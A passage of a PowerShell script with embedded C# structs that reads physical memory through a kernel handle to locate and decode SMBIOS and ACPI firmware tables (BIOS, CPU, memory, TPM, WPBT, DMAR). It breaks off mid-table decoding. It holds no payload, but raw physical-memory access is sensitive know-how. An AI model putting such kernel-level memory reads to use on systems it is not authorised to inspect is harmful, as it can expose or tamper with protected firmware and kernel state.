Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;

// Marshal helper - reads a struct from a byte array at any offset
// If fewer bytes are available than the struct size, remaining fields are zero-filled
public static class Fw
{
    public static object Read(byte[] data, int offset, Type t)
    {
        int size  = Marshal.SizeOf(t);
        int avail = data.Length - offset;
        if (avail <= 0) return null;

        if (avail >= size)
        {
            // Fast path: pin array and read directly (no copy)
            GCHandle h = GCHandle.Alloc(data, GCHandleType.Pinned);
            try
            {
                IntPtr p = new IntPtr(h.AddrOfPinnedObject().ToInt64() + offset);
                return Marshal.PtrToStructure(p, t);
            }
            finally { h.Free(); }
        }

        // Slow path: struct extends past available data, zero-fill remainder
        IntPtr ptr = Marshal.AllocHGlobal(size);
        try
        {
            byte[] z = new byte[size];
            Marshal.Copy(z, 0, ptr, size);
            Marshal.Copy(data, offset, ptr, avail);
            return Marshal.PtrToStructure(ptr, t);
        }
        finally { Marshal.FreeHGlobal(ptr); }
    }
}

// -------------------------------------------------------------------------
// SMBIOS Structs  (LayoutKind.Explicit - only fields we decode)
// -------------------------------------------------------------------------

[StructLayout(LayoutKind.Explicit, Size = 0x1A)]
public struct Bios0   // Type 0 - BIOS Information
{
    [FieldOffset(0x01)] public byte Length;
    [FieldOffset(0x04)] public byte Vendor;          // str index
    [FieldOffset(0x05)] public byte BiosVersion;     // str index
    [FieldOffset(0x08)] public byte ReleaseDate;     // str index
    [FieldOffset(0x09)] public byte RomSize;
    [FieldOffset(0x14)] public byte SysBiosMajor;
    [FieldOffset(0x15)] public byte SysBiosMinor;
    [FieldOffset(0x16)] public byte ECMajor;
    [FieldOffset(0x17)] public byte ECMinor;
    [FieldOffset(0x18)] public ushort ExtRomSize;
}

[StructLayout(LayoutKind.Explicit, Size = 0x1B)]
public struct Bios1   // Type 1 - System Information
{
    [FieldOffset(0x01)] public byte Length;
    [FieldOffset(0x04)] public byte Manufacturer;    // str
    [FieldOffset(0x05)] public byte ProductName;     // str
    [FieldOffset(0x06)] public byte Version;         // str
    [FieldOffset(0x07)] public byte SerialNumber;    // str
    // UUID = 16 bytes at 0x08, read from raw bytes via Format-Guid
    [FieldOffset(0x18)] public byte WakeUpType;
    [FieldOffset(0x19)] public byte SKUNumber;       // str
    [FieldOffset(0x1A)] public byte Family;          // str
}

[StructLayout(LayoutKind.Explicit, Size = 0x0F)]
public struct Bios2   // Type 2 - Baseboard
{
    [FieldOffset(0x01)] public byte Length;
    [FieldOffset(0x04)] public byte Manufacturer;    // str
    [FieldOffset(0x05)] public byte Product;         // str
    [FieldOffset(0x06)] public byte Version;         // str
    [FieldOffset(0x07)] public byte SerialNumber;    // str
    [FieldOffset(0x08)] public byte AssetTag;        // str
    [FieldOffset(0x0A)] public byte Location;        // str
}

[StructLayout(LayoutKind.Explicit, Size = 0x09)]
public struct Bios3   // Type 3 - Chassis
{
    [FieldOffset(0x01)] public byte Length;
    [FieldOffset(0x04)] public byte Manufacturer;    // str
    [FieldOffset(0x05)] public byte ChassisType;
    [FieldOffset(0x06)] public byte Version;         // str
    [FieldOffset(0x07)] public byte SerialNumber;    // str
    [FieldOffset(0x08)] public byte AssetTag;        // str
}

[StructLayout(LayoutKind.Explicit, Size = 0x30)]
public struct Bios4   // Type 4 - Processor
{
    [FieldOffset(0x01)] public byte Length;
    [FieldOffset(0x04)] public byte Socket;          // str
    [FieldOffset(0x07)] public byte Manufacturer;    // str
    [FieldOffset(0x10)] public byte Version;         // str
    [FieldOffset(0x14)] public ushort MaxSpeed;
    [FieldOffset(0x16)] public ushort CurrentSpeed;
    [FieldOffset(0x20)] public byte SerialNumber;    // str
    [FieldOffset(0x22)] public byte PartNumber;      // str
    [FieldOffset(0x23)] public byte CoreCount;
    [FieldOffset(0x24)] public byte CoreEnabled;
    [FieldOffset(0x25)] public byte ThreadCount;
    [FieldOffset(0x2A)] public ushort CoreCount2;
    [FieldOffset(0x2C)] public ushort CoreEnabled2;
    [FieldOffset(0x2E)] public ushort ThreadCount2;
}

[StructLayout(LayoutKind.Explicit, Size = 0x1B)]
public struct Bios7   // Type 7 - Cache
{
    [FieldOffset(0x01)] public byte Length;
    [FieldOffset(0x04)] public byte Socket;          // str
    [FieldOffset(0x05)] public ushort CacheConfig;
    [FieldOffset(0x07)] public ushort MaxSize;
    [FieldOffset(0x09)] public ushort InstalledSize;
    [FieldOffset(0x13)] public uint MaxSize2;
    [FieldOffset(0x17)] public uint InstalledSize2;
}

[StructLayout(LayoutKind.Explicit, Size = 0x17)]
public struct Bios16  // Type 16 - Physical Memory Array
{
    [FieldOffset(0x01)] public byte Length;
    [FieldOffset(0x05)] public byte Use;
    [FieldOffset(0x07)] public uint MaxCapacity;
    [FieldOffset(0x0D)] public ushort NumberOfDevices;
    [FieldOffset(0x0F)] public long ExtMaxCapacity;
}

[StructLayout(LayoutKind.Explicit, Size = 0x54)]
public struct Bios17  // Type 17 - Memory Device
{
    [FieldOffset(0x01)] public byte Length;
    [FieldOffset(0x0C)] public ushort Size;
    [FieldOffset(0x0E)] public byte FormFactor;
    [FieldOffset(0x10)] public byte DeviceLocator;   // str
    [FieldOffset(0x11)] public byte BankLocator;     // str
    [FieldOffset(0x12)] public byte MemoryType;
    [FieldOffset(0x15)] public ushort Speed;
    [FieldOffset(0x17)] public byte Manufacturer;    // str
    [FieldOffset(0x18)] public byte SerialNumber;    // str
    [FieldOffset(0x1A)] public byte PartNumber;      // str
    [FieldOffset(0x1C)] public uint ExtendedSize;
    [FieldOffset(0x20)] public ushort ConfiguredSpeed;
    [FieldOffset(0x26)] public ushort ConfiguredVoltage;
    [FieldOffset(0x4C)] public uint ExtSpeed;
    [FieldOffset(0x50)] public uint ExtConfiguredSpeed;
}

[StructLayout(LayoutKind.Explicit, Size = 0x0F)]
public struct Bios43  // Type 43 - TPM Device
{
    [FieldOffset(0x01)] public byte Length;
    // VendorID = 4 bytes ASCII at 0x04, read from raw bytes
    [FieldOffset(0x08)] public byte SpecMajor;
    [FieldOffset(0x09)] public byte SpecMinor;
    [FieldOffset(0x0E)] public byte Description;     // str
}

// -------------------------------------------------------------------------
// ACPI Structs  (FieldOffset relative to table start = byte 0 of table)
// -------------------------------------------------------------------------

[StructLayout(LayoutKind.Explicit, Size = 148)]
public struct Facp
{
    [FieldOffset(36)]  public uint   FACS;
    [FieldOffset(40)]  public uint   DSDT;
    [FieldOffset(46)]  public ushort SCI_INT;
    [FieldOffset(48)]  public uint   SMI_CMD;
    [FieldOffset(52)]  public byte   ACPI_ENABLE;
    [FieldOffset(53)]  public byte   ACPI_DISABLE;
    [FieldOffset(91)]  public byte   PM_TMR_LEN;
    [FieldOffset(112)] public uint   Flags;
    [FieldOffset(140)] public long   X_DSDT;
}

[StructLayout(LayoutKind.Explicit, Size = 44)]
public struct Madt   // APIC / MADT header (sub-entries parsed in loop)
{
    [FieldOffset(36)] public uint LocalApicAddr;
    [FieldOffset(40)] public uint Flags;
}

[StructLayout(LayoutKind.Sequential, Pack = 1)]
public struct McfgSeg  // one MCFG segment entry = 16 bytes
{
    public long   BaseAddress;
    public ushort PciSegment;
    public byte   StartBus;
    public byte   EndBus;
    public uint   Reserved;
}

[StructLayout(LayoutKind.Explicit, Size = 56)]
public struct Hpet
{
    [FieldOffset(36)] public uint   EventTimerBlockId;
    [FieldOffset(44)] public long   BaseAddress;
    [FieldOffset(52)] public byte   HpetNumber;
    [FieldOffset(53)] public ushort MinClockTick;
}

[StructLayout(LayoutKind.Explicit, Size = 48)]
public struct Dmar   // DMAR header (remapping structures parsed in loop)
{
    [FieldOffset(36)] public byte HostAddrWidth;
    [FieldOffset(37)] public byte Flags;
}

[StructLayout(LayoutKind.Explicit, Size = 52)]
public struct Tpm2
{
    [FieldOffset(36)] public ushort PlatformClass;
    [FieldOffset(40)] public long   ControlArea;
    [FieldOffset(48)] public uint   StartMethod;
}

[StructLayout(LayoutKind.Explicit, Size = 52)]
public struct Wpbt
{
    [FieldOffset(36)] public uint BinarySize;
    [FieldOffset(40)] public long BinaryPA;
    [FieldOffset(48)] public byte ContentType;
}

[StructLayout(LayoutKind.Explicit, Size = 56)]
public struct Bgrt
{
    [FieldOffset(36)] public ushort Version;
    [FieldOffset(38)] public byte   Status;
    [FieldOffset(39)] public byte   ImageType;
    [FieldOffset(40)] public long   ImageAddress;
    [FieldOffset(48)] public uint   ImageOffsetX;
    [FieldOffset(52)] public uint   ImageOffsetY;
}

[StructLayout(LayoutKind.Explicit, Size = 40)]
public struct Wsmt
{
    [FieldOffset(36)] public uint ProtectionFlags;
}
'@
}
function Dump-FirmwareTables {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Int64]$SmbiosFallbackPA = 0x77925000,
        [int]$SmbiosFallbackSize = 0x1516,
        [Int64]$KnownRsdpPA = 0,
        [int]$AcpiDumpMax = 256,          # max bytes to read/dump per ACPI table (0 = full)
        [switch]$IncludeHexDump,
        [switch]$Brief                     # skip raw hex, tables only
    )

    Assert-KernelHandle $Handle

    # -- helpers --

    function Get-SmbiosString([byte[]]$Data, [int]$HeaderLen, [int]$EndPos, [int]$Index) {
        if ($Index -le 0) { return '' }
        $pos = $HeaderLen; $n = 1
        while ($pos -lt $EndPos) {
            if ($Data[$pos] -eq 0) { return '' }
            $start = $pos
            while ($pos -lt $EndPos -and $Data[$pos] -ne 0) { $pos++ }
            if ($n -eq $Index) {
                return [System.Text.Encoding]::ASCII.GetString($Data, $start, $pos - $start)
            }
            $pos++; $n++
        }
        return ''
    }

    function Read-Phys([Int64]$PA, [int]$Size) {
        [byte[]](Read-PhysicalMemory -Handle $Handle -PhysicalAddress $PA -Size $Size -CacheType Cached -UseMmCopyMemory $true).Bytes
    }

    function Format-Guid([byte[]]$b, [int]$off) {
        if ($b.Length -lt ($off + 16)) { return '?' }
        $d1 = [BitConverter]::ToUInt32($b, $off)
        $d2 = [BitConverter]::ToUInt16($b, $off + 4)
        $d3 = [BitConverter]::ToUInt16($b, $off + 6)
        $tail = ($b[($off+8)..($off+15)] | ForEach-Object { '{0:X2}' -f $_ }) -join ''
        '{0:X8}-{1:X4}-{2:X4}-{3}-{4}' -f $d1, $d2, $d3, $tail.Substring(0,4), $tail.Substring(4)
    }

    # -- SMBIOS type name map --

    $typeNames = @{
        0   = 'BIOS Information'
        1   = 'System Information'
        2   = 'Baseboard / Module Information'
        3   = 'System Enclosure / Chassis'
        4   = 'Processor Information'
        7   = 'Cache Information'
        8   = 'Port Connector Information'
        9   = 'System Slots'
        10  = 'On Board Devices Information'
        11  = 'OEM Strings'
        12  = 'System Configuration Options'
        13  = 'BIOS Language Information'
        14  = 'Group Associations'
        16  = 'Physical Memory Array'
        17  = 'Memory Device'
        19  = 'Memory Array Mapped Address'
        20  = 'Memory Device Mapped Address'
        26  = 'Voltage Probe'
        32  = 'System Boot Information'
        34  = 'Management Device'
        35  = 'Management Device Component'
        36  = 'Management Device Threshold Data'
        40  = 'Additional Information'
        41  = 'Onboard Devices Extended Information'
        43  = 'TPM Device'
        44  = 'Processor Additional Information'
        45  = 'Firmware Inventory Information'
        126 = 'Inactive'
        127 = 'End-of-Table'
    }

    $chassisTypes = @{
        1='Other'; 2='Unknown'; 3='Desktop'; 4='Low Profile Desktop'
        5='Pizza Box'; 6='Mini Tower'; 7='Tower'; 8='Portable'
        9='Laptop'; 10='Notebook'; 11='Hand Held'; 12='Docking Station'
        13='All in One'; 14='Sub Notebook'; 15='Space-Saving'
        16='Lunch Box'; 17='Main Server Chassis'; 18='Expansion Chassis'
        19='SubChassis'; 20='Bus Expansion Chassis'; 21='Peripheral Chassis'
        22='RAID Chassis'; 23='Rack Mount Chassis'; 24='Sealed-case PC'
        25='Multi-system chassis'; 26='Compact PCI'; 27='Advanced TCA'
        28='Blade'; 29='Blade Enclosure'; 30='Tablet'; 31='Convertible'
        32='Detachable'; 33='IoT Gateway'; 34='Embedded PC'
        35='Mini PC'; 36='Stick PC'
    }

    $memFormFactors = @{
        1='Other'; 2='Unknown'; 3='SIMM'; 4='SIP'; 5='Chip'; 6='DIP'
        7='ZIP'; 8='Proprietary Card'; 9='DIMM'; 10='TSOP'; 11='Row of chips'
        12='RIMM'; 13='SODIMM'; 14='SRIMM'; 15='FB-DIMM'; 16='Die'
    }

    $memTypes = @{
        1='Other'; 2='Unknown'; 3='DRAM'; 4='EDRAM'; 5='VRAM'; 6='SRAM'
        7='RAM'; 8='ROM'; 9='FLASH'; 10='EEPROM'; 11='FEPROM'; 12='EPROM'
        13='CDRAM'; 14='3DRAM'; 15='SDRAM'; 16='SGRAM'; 17='RDRAM'
        18='DDR'; 19='DDR2'; 20='DDR2 FB-DIMM'; 24='DDR3'; 26='DDR4'
        27='LPDDR'; 28='LPDDR2'; 29='LPDDR3'; 30='LPDDR4'; 34='DDR5'
        35='LPDDR5'; 36='DDR5 NVDIMM'
    }

    # ===================================
    # 1. SMBIOS
    # ===================================

    $epBytes   = Read-Phys -PA 0xF0000 -Size 0x10000
    $smbiosPA  = [Int64]0
    $smbiosLen = 0
    $epVersion = ''

    for ($i = 0; $i + 24 -le $epBytes.Length; $i += 16) {
        $sig3 = [System.Text.Encoding]::ASCII.GetString($epBytes, $i, 5)
        $sig2 = [System.Text.Encoding]::ASCII.GetString($epBytes, $i, 4)
        if ($sig3 -eq '_SM3_') {
            $majVer    = $epBytes[$i + 7]
            $minVer    = $epBytes[$i + 8]
            $epVersion = "SMBIOS {0}.{1} (64-bit entry point)" -f $majVer, $minVer
            $smbiosLen = [BitConverter]::ToUInt32($epBytes, $i + 12)
            $smbiosPA  = [BitConverter]::ToInt64($epBytes, $i + 16)
            break
        }
        if ($sig2 -eq '_SM_' -and ($i + 31) -le $epBytes.Length) {
            $majVer    = $epBytes[$i + 6]
            $minVer    = $epBytes[$i + 7]
            $epVersion = "SMBIOS {0}.{1} (32-bit entry point)" -f $majVer, $minVer
            $smbiosLen = [BitConverter]::ToUInt16($epBytes, $i + 22)
            $smbiosPA  = [BitConverter]::ToInt32($epBytes, $i + 24)
            break
        }
    }

    if ($smbiosPA -eq 0 -or $smbiosLen -le 0) {
        $smbiosPA  = $SmbiosFallbackPA
        $smbiosLen = $SmbiosFallbackSize
        if (-not $epVersion) { $epVersion = '(fallback address)' }
    }

    $smbiosData    = Read-Phys -PA $smbiosPA -Size $smbiosLen
    $smbiosRecords = New-Object System.Collections.Generic.List[object]
    $off = 0; $idx = 0

    while ($off + 4 -le $smbiosData.Length) {
        $type   = [int]$smbiosData[$off]
        $length = [int]$smbiosData[$off + 1]
        if ($length -lt 4 -or ($off + $length) -gt $smbiosData.Length) { break }

        $handleVal = [BitConverter]::ToUInt16($smbiosData, $off + 2)
        $strStart  = $off + $length
        $endPos    = $strStart

        while (($endPos + 1) -lt $smbiosData.Length) {
            if ($smbiosData[$endPos] -eq 0 -and $smbiosData[$endPos + 1] -eq 0) {
                $endPos += 2; break
            }
            $endPos++
        }
        if ($endPos -gt $smbiosData.Length) { $endPos = $smbiosData.Length }

        # collect string table
        $strList = New-Object System.Collections.Generic.List[string]
        $pos = $strStart; $sNum = 1
        while ($pos -lt ($endPos - 1)) {
            if ($smbiosData[$pos] -eq 0) { break }
            $start = $pos
            while ($pos -lt $endPos -and $smbiosData[$pos] -ne 0) { $pos++ }
            $strList.Add([System.Text.Encoding]::ASCII.GetString($smbiosData, $start, $pos - $start))
            $pos++; $sNum++
        }

        # string lookup by 1-based index
        $str = { param([int]$si) Get-SmbiosString $smbiosData $strStart $endPos $si }

        $tName  = if ($typeNames.ContainsKey($type)) { $typeNames[$type] } else { "Type $type" }
        $fields = [ordered]@{}

        # -- decode structured fields per type using C# structs --

        switch ($type) {
            0 { # BIOS Information
                $s = [Fw]::Read($smbiosData, $off, [Bios0])
                if ($length -ge 18) {
                    $fields['Vendor']       = & $str $s.Vendor
                    $fields['BIOS Version'] = & $str $s.BiosVersion
                    $fields['Release Date'] = & $str $s.ReleaseDate
                    if ($s.RomSize -ne 0xFF) {
                        $fields['ROM Size'] = '{0} KB' -f (64 * ($s.RomSize + 1))
                    } elseif ($length -ge 0x1A) {
                        $unit = if ((($s.ExtRomSize -shr 14) -band 0x03) -eq 0) { 'MB' } else { 'GB' }
                        $fields['ROM Size'] = '{0} {1}' -f ($s.ExtRomSize -band 0x3FFF), $unit
                    }
                }
                if ($length -ge 0x16) {
                    $fields['System BIOS Major'] = $s.SysBiosMajor
                    $fields['System BIOS Minor'] = $s.SysBiosMinor
                }
                if ($length -ge 0x18) {
                    $fields['EC Firmware Major'] = $s.ECMajor
                    $fields['EC Firmware Minor'] = $s.ECMinor
                }
            }
            1 { # System Information
                $s = [Fw]::Read($smbiosData, $off, [Bios1])
                if ($length -ge 0x08) {
                    $fields['Manufacturer']  = & $str $s.Manufacturer
                    $fields['Product Name']  = & $str $s.ProductName
                    $fields['Version']       = & $str $s.Version
                    $fields['Serial Number'] = & $str $s.SerialNumber
                }
                if ($length -ge 0x19) {
                    $fields['UUID'] = Format-Guid $smbiosData ($off + 0x08)
                    $wakeUp = @{ 0='Reserved'; 1='Other'; 2='Unknown'; 3='APM Timer'
                                 4='Modem Ring'; 5='LAN Remote'; 6='Power Switch'
                                 7='PCI PME#'; 8='AC Power Restored' }
                    $wk = [int]$s.WakeUpType
                    $fields['Wake-up Type'] = if ($wakeUp.ContainsKey($wk)) { $wakeUp[$wk] } else { "0x{0:X2}" -f $wk }
                }
                if ($length -ge 0x1B) {
                    $fields['SKU Number'] = & $str $s.SKUNumber
                    $fields['Family']     = & $str $s.Family
                }
            }
            2 { # Baseboard
                $s = [Fw]::Read($smbiosData, $off, [Bios2])
                if ($length -ge 0x08) {
                    $fields['Manufacturer']  = & $str $s.Manufacturer
                    $fields['Product']       = & $str $s.Product
                    $fields['Version']       = & $str $s.Version
                    $fields['Serial Number'] = & $str $s.SerialNumber
                }
                if ($length -ge 0x09) { $fields['Asset Tag'] = & $str $s.AssetTag }
                if ($length -ge 0x0E) { $fields['Location']  = & $str $s.Location }
            }
            3 { # Chassis
                $s = [Fw]::Read($smbiosData, $off, [Bios3])
                if ($length -ge 0x09) {
                    $fields['Manufacturer'] = & $str $s.Manufacturer
                    $ctRaw = [int]$s.ChassisType -band 0x7F
                    $fields['Chassis Type'] = if ($chassisTypes.ContainsKey($ctRaw)) { $chassisTypes[$ctRaw] } else { "0x{0:X2}" -f $ctRaw }
                    $fields['Version']       = & $str $s.Version
                    $fields['Serial Number'] = & $str $s.SerialNumber
                    $fields['Asset Tag']     = & $str $s.AssetTag
                }
            }
            4 { # Processor
                $s = [Fw]::Read($smbiosData, $off, [Bios4])
                if ($length -ge 0x1A) {
                    $fields['Socket']        = & $str $s.Socket
                    $fields['Manufacturer']  = & $str $s.Manufacturer
                    $fields['Version']       = & $str $s.Version
                    if ($s.MaxSpeed)     { $fields['Max Speed']     = "$($s.MaxSpeed) MHz" }
                    if ($s.CurrentSpeed) { $fields['Current Speed'] = "$($s.CurrentSpeed) MHz" }
                }
                if ($length -ge 0x28) {
                    $fields['Core Count']   = $s.CoreCount
                    $fields['Core Enabled'] = $s.CoreEnabled
                    $fields['Thread Count'] = $s.ThreadCount
                }
                if ($length -ge 0x30) {
                    if ($s.CoreCount2)   { $fields['Core Count']   = $s.CoreCount2 }
                    if ($s.CoreEnabled2) { $fields['Core Enabled'] = $s.CoreEnabled2 }
                    if ($s.ThreadCount2) { $fields['Thread Count'] = $s.ThreadCount2 }
                }
                if ($length -ge 0x32) {
                    $fields['Serial Number'] = & $str $s.SerialNumber
                    $fields['Part Number']   = & $str $s.PartNumber
                }
            }
            7 { # Cache
                $s = [Fw]::Read($smbiosData, $off, [Bios7])
                if ($length -ge 0x13) {
                    $fields['Socket'] = & $str $s.Socket
                    $level = ($s.CacheConfig -band 0x07) + 1
                    $fields['Level'] = "L$level"

                    $granMax  = if ($s.MaxSize -band 0x8000) { 64 } else { 1 }
                    $granInst = if ($s.InstalledSize -band 0x8000) { 64 } else { 1 }
                    $fields['Max Size']       = '{0} KB' -f (($s.MaxSize -band 0x7FFF) * $granMax)
                    $fields['Installed Size'] = '{0} KB' -f (($s.InstalledSize -band 0x7FFF) * $granInst)
                }
                if ($length -ge 0x1B) {
                    if ($s.MaxSize2 -band 0x80000000) {
                        $fields['Max Size'] = '{0} KB' -f (($s.MaxSize2 -band 0x7FFFFFFF) * 64)
                    } elseif ($s.MaxSize2 -ne 0) {
                        $fields['Max Size'] = '{0} KB' -f $s.MaxSize2
                    }
                    if ($s.InstalledSize2 -band 0x80000000) {
                        $fields['Installed Size'] = '{0} KB' -f (($s.InstalledSize2 -band 0x7FFFFFFF) * 64)
                    } elseif ($s.InstalledSize2 -ne 0) {
                        $fields['Installed Size'] = '{0} KB' -f $s.InstalledSize2
                    }
                }
            }
            16 { # Physical Memory Array
                $s = [Fw]::Read($smbiosData, $off, [Bios16])
                if ($length -ge 0x0F) {
                    $use = @{ 1='Other'; 2='Unknown'; 3='System Memory'; 4='Video Memory'
                              5='Flash Memory'; 6='Non-volatile RAM'; 7='Cache Memory' }
                    $u = [int]$s.Use
                    $fields['Use'] = if ($use.ContainsKey($u)) { $use[$u] } else { "0x{0:X2}" -f $u }
                    if ($s.MaxCapacity -eq 0x80000000 -and $length -ge 0x17) {
                        $fields['Max Capacity'] = '{0:N0} GB' -f ($s.ExtMaxCapacity / 1MB)
                    } else {
                        $fields['Max Capacity'] = '{0:N0} GB' -f ($s.MaxCapacity / 1MB)
                    }
                    $fields['Num Devices'] = $s.NumberOfDevices
                }
            }
            17 { # Memory Device
                $s = [Fw]::Read($smbiosData, $off, [Bios17])
                if ($length -ge 0x15) {
                    if ($s.Size -eq 0) {
                        $fields['Size'] = 'Not Installed'
                    } elseif ($s.Size -eq 0x7FFF -and $length -ge 0x20) {
                        $fields['Size'] = '{0} MB' -f ($s.ExtendedSize -band 0x7FFFFFFF)
                    } elseif ($s.Size -ne 0xFFFF) {
                        $unit = if ($s.Size -band 0x8000) { 'KB' } else { 'MB' }
                        $fields['Size'] = '{0} {1}' -f ($s.Size -band 0x7FFF), $unit
                    }

                    $ff = [int]$s.FormFactor
                    $fields['Form Factor'] = if ($memFormFactors.ContainsKey($ff)) { $memFormFactors[$ff] } else { "0x{0:X2}" -f $ff }
                    $fields['Locator']      = & $str $s.DeviceLocator
                    $fields['Bank Locator'] = & $str $s.BankLocator

                    $mt = [int]$s.MemoryType
                    $fields['Memory Type'] = if ($memTypes.ContainsKey($mt)) { $memTypes[$mt] } else { "0x{0:X2}" -f $mt }

                    if ($length -ge 0x17 -and $s.Speed) {
                        $fields['Speed'] = "$($s.Speed) MT/s"
                    }
                    if ($length -ge 0x1B) {
                        $fields['Manufacturer']  = & $str $s.Manufacturer
                        $fields['Serial Number'] = & $str $s.SerialNumber
                        $fields['Part Number']   = & $str $s.PartNumber
                    }
                    if ($length -ge 0x22 -and $s.ConfiguredSpeed) {
                        $fields['Configured Speed'] = "$($s.ConfiguredSpeed) MT/s"
                    }
                    if ($length -ge 0x28 -and $s.ConfiguredVoltage) {
                        $fields['Configured Voltage'] = '{0:N3} V' -f ($s.ConfiguredVoltage / 1000.0)
                    }
                    if ($length -ge 0x54) {
                        if ($s.ExtSpeed)           { $fields['Speed'] = "$($s.ExtSpeed) MT/s" }
                        if ($s.ExtConfiguredSpeed)  { $fields['Configured Speed'] = "$($s.ExtConfiguredSpeed) MT/s" }
                    }
                }
            }
            43 { # TPM Device
                $s = [Fw]::Read($smbiosData, $off, [Bios43])
                if ($length -ge 0x0B) {
                    $fields['Vendor ID'] = [System.Text.Encoding]::ASCII.GetString($smbiosData, $off + 0x04, 4).Trim([char]0)
                    $fields['Spec Version'] = "$($s.SpecMajor).$($s.SpecMinor)"
                }
                if ($length -ge 0x0F) {
                    $fields['Description'] = & $str $s.Description
                }
            }
        }

        $strDisplay = for ($s2 = 0; $s2 -lt $strList.Count; $s2++) {
            "[{0}] {1}" -f ($s2 + 1), $strList[$s2]
        }

        $smbiosRecords.Add([PSCustomObject]@{
            Index   = $idx
            Type    = $type
            Name    = $tName
            Handle  = '0x{0:X4}' -f $handleVal
            Fields  = $fields
            Strings = ($strDisplay -join ' ; ')
        })

        $idx++
        if ($type -eq 127) { break }
        $off = $endPos
    }

    # ===================================
    # 2. ACPI
    # ===================================

    $rsdpPA  = [Int64]$KnownRsdpPA
    $rsdpBuf = $null

    if ($rsdpPA -eq 0) {
        $ebdaRange = Read-Phys -PA 0xE0000 -Size 0x20000
        for ($i = 0; $i + 20 -le $ebdaRange.Length; $i += 16) {
            if ([System.Text.Encoding]::ASCII.GetString($ebdaRange, $i, 8) -eq 'RSD PTR ') {
                $rsdpPA  = [Int64](0xE0000 + $i)
                $rsdpBuf = $ebdaRange[$i..([Math]::Min($i + 35, $ebdaRange.Length - 1))]
                break
            }
        }
    } else {
        $rsdpBuf = Read-Phys -PA $rsdpPA -Size 36
    }

    $acpiTables = New-Object System.Collections.Generic.List[object]
    $rootInfo   = $null
    $acpiRev    = -1

    if ($rsdpPA -ne 0 -and $rsdpBuf -and $rsdpBuf.Length -ge 20) {
        $acpiRev  = $rsdpBuf[15]
        $rsdtPA   = [Int64][BitConverter]::ToUInt32($rsdpBuf, 16)
        $xsdtPA   = if ($acpiRev -ge 2 -and $rsdpBuf.Length -ge 24) { [BitConverter]::ToInt64($rsdpBuf, 24) } else { [Int64]0 }
        $rootPA   = if ($xsdtPA -ne 0) { $xsdtPA } else { $rsdtPA }
        $ptrSize  = if ($xsdtPA -ne 0) { 8 } else { 4 }
        $rootKind = if ($xsdtPA -ne 0) { 'XSDT' } else { 'RSDT' }
        $rootInfo = "{0} @ 0x{1:X} (RSDP rev {2} @ 0x{3:X})" -f $rootKind, ([UInt64]$rootPA), $acpiRev, ([UInt64]$rsdpPA)

        # read XSDT/RSDT header to get exact length, then read just that
        $rootHdr = Read-Phys -PA $rootPA -Size 36
        if ($rootHdr -and $rootHdr.Length -ge 36) {
            $rootLen = [BitConverter]::ToUInt32($rootHdr, 4)
            if ($rootLen -ge 36 -and $rootLen -le 0x100000) {
                $rootFull = Read-Phys -PA $rootPA -Size ([int]$rootLen)

                # collect all entry PAs from XSDT/RSDT
                $entryPAs = [System.Collections.Generic.List[Int64]]::new()
                $rootEnd  = [Math]::Min([int]$rootLen, $rootFull.Length)
                for ($pos = 36; ($pos + $ptrSize) -le $rootEnd; $pos += $ptrSize) {
                    $epa = if ($ptrSize -eq 8) { [BitConverter]::ToInt64($rootFull, $pos) } else { [Int64][BitConverter]::ToUInt32($rootFull, $pos) }
                    if ($epa -ne 0) { $entryPAs.Add($epa) }
                }

                # bulk-read: page-align start down, end up, one IOCTL
                $acpiBulk = $null
                [Int64]$bulkBase = 0
                if ($entryPAs.Count -gt 0) {
                    [Int64]$minPA = $entryPAs[0]; [Int64]$maxPA = $entryPAs[0]
                    foreach ($epa in $entryPAs) {
                        if ($epa -lt $minPA) { $minPA = $epa }
                        if ($epa -gt $maxPA) { $maxPA = $epa }
                    }
                    # align to 4K pages: start = page floor, end = page ceil past last table
                    $bulkBase = $minPA -band ([Int64](-bnot 0xFFF))                          # round down to page
                    [Int64]$bulkEnd = (($maxPA + 0x1000) + 0xFFF) -band ([Int64](-bnot 0xFFF))  # +4K per table, round up
                    $bulkSize = [int][Math]::Min($bulkEnd - $bulkBase, 0x40000)              # cap 256KB
                    $acpiBulk = Read-Phys -PA $bulkBase -Size $bulkSize
                }

                foreach ($entryPA in $entryPAs) {
                    # slice from bulk buffer, fallback to single read
                    $bulkOff = [int]($entryPA - $bulkBase)
                    if ($acpiBulk -and $bulkOff -ge 0 -and ($bulkOff + 36) -le $acpiBulk.Length) {
                        $tLen = [BitConverter]::ToUInt32($acpiBulk, $bulkOff + 4)
                        if ($tLen -lt 36 -or $tLen -gt 0x100000) { continue }
                        $wantLen = if ($AcpiDumpMax -gt 0) { [Math]::Min($AcpiDumpMax, [int]$tLen) } else { [int]$tLen }
                        if (($bulkOff + $wantLen) -le $acpiBulk.Length) {
                            $tBytes = [byte[]]::new($wantLen)
                            [Array]::Copy($acpiBulk, $bulkOff, $tBytes, 0, $wantLen)
                        } else {
                            $tBytes = Read-Phys -PA $entryPA -Size $wantLen
                        }
                    } else {
                        $tBytes = Read-Phys -PA $entryPA -Size ([Math]::Max(256, 36))
                        if (-not $tBytes -or $tBytes.Length -lt 36) { continue }
                        $tLen = [BitConverter]::ToUInt32($tBytes, 4)
                        if ($tLen -lt 36 -or $tLen -gt 0x100000) { continue }
                        $wantLen = if ($AcpiDumpMax -gt 0) { [Math]::Min($AcpiDumpMax, [int]$tLen) } else { [int]$tLen }
                        if ($tBytes.Length -lt $wantLen) { $tBytes = Read-Phys -PA $entryPA -Size $wantLen }
                        elseif ($tBytes.Length -gt $wantLen) { $tBytes = $tBytes[0..($wantLen - 1)] }
                    }
                    if (-not $tBytes -or $tBytes.Length -lt 36) { continue }

                    $sig    = [System.Text.Encoding]::ASCII.GetString($tBytes, 0, 4)
                    $oemId  = ([System.Text.Encoding]::ASCII.GetString($tBytes, 10, 6)).Trim()
                    $oemTbl = ([System.Text.Encoding]::ASCII.GetString($tBytes, 16, 8)).Trim()
                    $oemRev = [BitConverter]::ToUInt32($tBytes, 24)
                    $creatorId  = [System.Text.Encoding]::ASCII.GetString($tBytes, 28, 4)
                    $creatorRev = [BitConverter]::ToUInt32($tBytes, 32)

                    # -- per-signature field decoding using C# structs --
                    $decoded = [ordered]@{}

                    switch ($sig.Trim()) {
                        'FACP' {
                            if ($tBytes.Length -ge 116) {
                                $f = [Fw]::Read($tBytes, 0, [Facp])
                                $decoded['FACS']           = '0x{0:X}' -f $f.FACS
                                $decoded['DSDT']           = '0x{0:X}' -f $f.DSDT
                                $decoded['SCI Interrupt']  = $f.SCI_INT
